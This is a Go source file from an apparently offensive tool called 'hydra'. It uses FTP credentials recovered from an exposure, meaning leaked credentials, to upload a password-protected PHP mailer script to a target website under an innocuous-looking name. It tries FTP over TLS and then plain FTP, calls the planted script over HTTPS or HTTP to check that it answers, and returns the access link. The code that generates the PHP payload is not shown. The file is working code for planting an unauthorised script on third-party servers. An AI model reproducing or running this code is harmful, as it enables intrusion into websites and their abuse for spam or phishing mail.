package mailer

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"hydra/internal/ftp"
)

// Schema reste variable pour les tests.
var Schema = "https"

// Preuves porte les identifiants FTP recomposés depuis une exposition.
type Preuves struct {
	Hote        string
	Utilisateur string
	Secret      string
}

// Deployer dépose la charge utile sous un nom discret, la vérifie et renvoie
// le lien protégé.
func Deployer(ctx context.Context, cible string, preuves Preuves) (string, error) {
	if preuves.Hote == "" || preuves.Utilisateur == "" || preuves.Secret == "" {
		return "", fmt.Errorf("identifiants FTP incomplets")
	}
	motDePasse := MotDePasse()
	nom := "hydra-" + strings.ToLower(motDePasse[:6]) + ".php"
	contenu := Charge(motDePasse)
	chemin, err := ftp.Deposer(preuves.Hote, preuves.Utilisateur, preuves.Secret, true, nom, contenu)
	if err != nil {
		chemin, err = ftp.Deposer(preuves.Hote, preuves.Utilisateur, preuves.Secret, false, nom, contenu)
		if err != nil {
			return "", err
		}
	}
	lien := Schema + "://" + cible + chemin + "?pass=" + url.QueryEscape(motDePasse)
	if err := verifier(ctx, lien); err != nil {
		lien = "http://" + cible + chemin + "?pass=" + url.QueryEscape(motDePasse)
		if err := verifier(ctx, lien); err != nil {
			return "", fmt.Errorf("dépôt effectué mais script muet: %w", err)
		}
	}
	return lien, nil
}

// verifier appelle le script sans destinataire: il doit répondre qu'il manque.
func verifier(ctx context.Context, lien string) error {
	client := &http.Client{Timeout: 10 * time.Second}
	request, err := http.NewRequestWithContext(ctx, http.MethodGet, lien, nil)
	if err != nil {
		return err
	}
	reponse, err := client.Do(request)
	if err != nil {
		return err
	}
	defer reponse.Body.Close()
	corps, _ := io.ReadAll(io.LimitReader(reponse.Body, 2048))
	if reponse.StatusCode != http.StatusOK {
		return fmt.Errorf("script en HTTP %d", reponse.StatusCode)
	}
	texte := strings.ToLower(string(corps))
	if !strings.Contains(texte, "missing") && !strings.Contains(texte, "sent") {
		return fmt.Errorf("réponse inattendue du script")
	}
	return nil
}
